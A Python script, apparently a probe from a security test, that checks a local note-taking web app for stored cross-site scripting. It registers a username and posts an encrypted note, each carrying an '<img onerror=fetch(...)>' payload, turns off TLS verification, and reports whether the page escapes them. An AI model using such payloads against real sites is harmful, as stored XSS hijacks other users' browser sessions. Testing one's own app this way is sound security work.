#!/usr/bin/env python3
from __future__ import annotations

import argparse
import base64
import hashlib
import json
import os
import ssl
import time
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar

from cryptography.hazmat.primitives.ciphers.aead import AESGCM


def b64(raw: bytes) -> str:
    return base64.b64encode(raw).decode("ascii")


def derive_key(username: str, password: str) -> bytes:
    salt = ("varnished-notes:v1:" + username).encode()
    return hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 200000, 32)


def encrypt_field(key: bytes, plaintext: str) -> str:
    nonce = os.urandom(12)
    ct = AESGCM(key).encrypt(nonce, plaintext.encode(), None)
    return b64(nonce + ct)


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.cj = CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.cj),
            urllib.request.HTTPSHandler(context=ssl._create_unverified_context()),
        )

    def post(self, path: str, data: dict[str, str]) -> str:
        req = urllib.request.Request(
            self.base + path,
            data=urllib.parse.urlencode(data).encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            method="POST",
        )
        with self.opener.open(req, timeout=10) as r:
            return r.read().decode("utf-8", "replace")

    def get(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=10) as r:
            return r.read().decode("utf-8", "replace")


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://127.0.0.1:33185")
    ap.add_argument("--marker", default="__xss_cross_user_attempt15__")
    args = ap.parse_args()

    username = f"""<img src=x onerror="fetch('/{args.marker}')">"""
    password = "pw_cross_user_attempt15"
    key = derive_key(username, password)
    c = Client(args.base)
    c.post("/register", {"username": b64(username.encode()), "key": key.hex()})
    note = f"""<img src=x onerror="fetch('/{args.marker}_note')">"""
    c.post("/note", {"enc_note": encrypt_field(key, note)})
    page = c.get("/note")
    result = {
        "marker": args.marker,
        "username_payload": username,
        "note_payload": note,
        "own_page_has_escaped_username": "&lt;img" in page,
        "own_page_has_raw_username": username in page,
        "own_page_has_note_marker": args.marker + "_note" in page,
        "timestamp": int(time.time()),
    }
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    main()
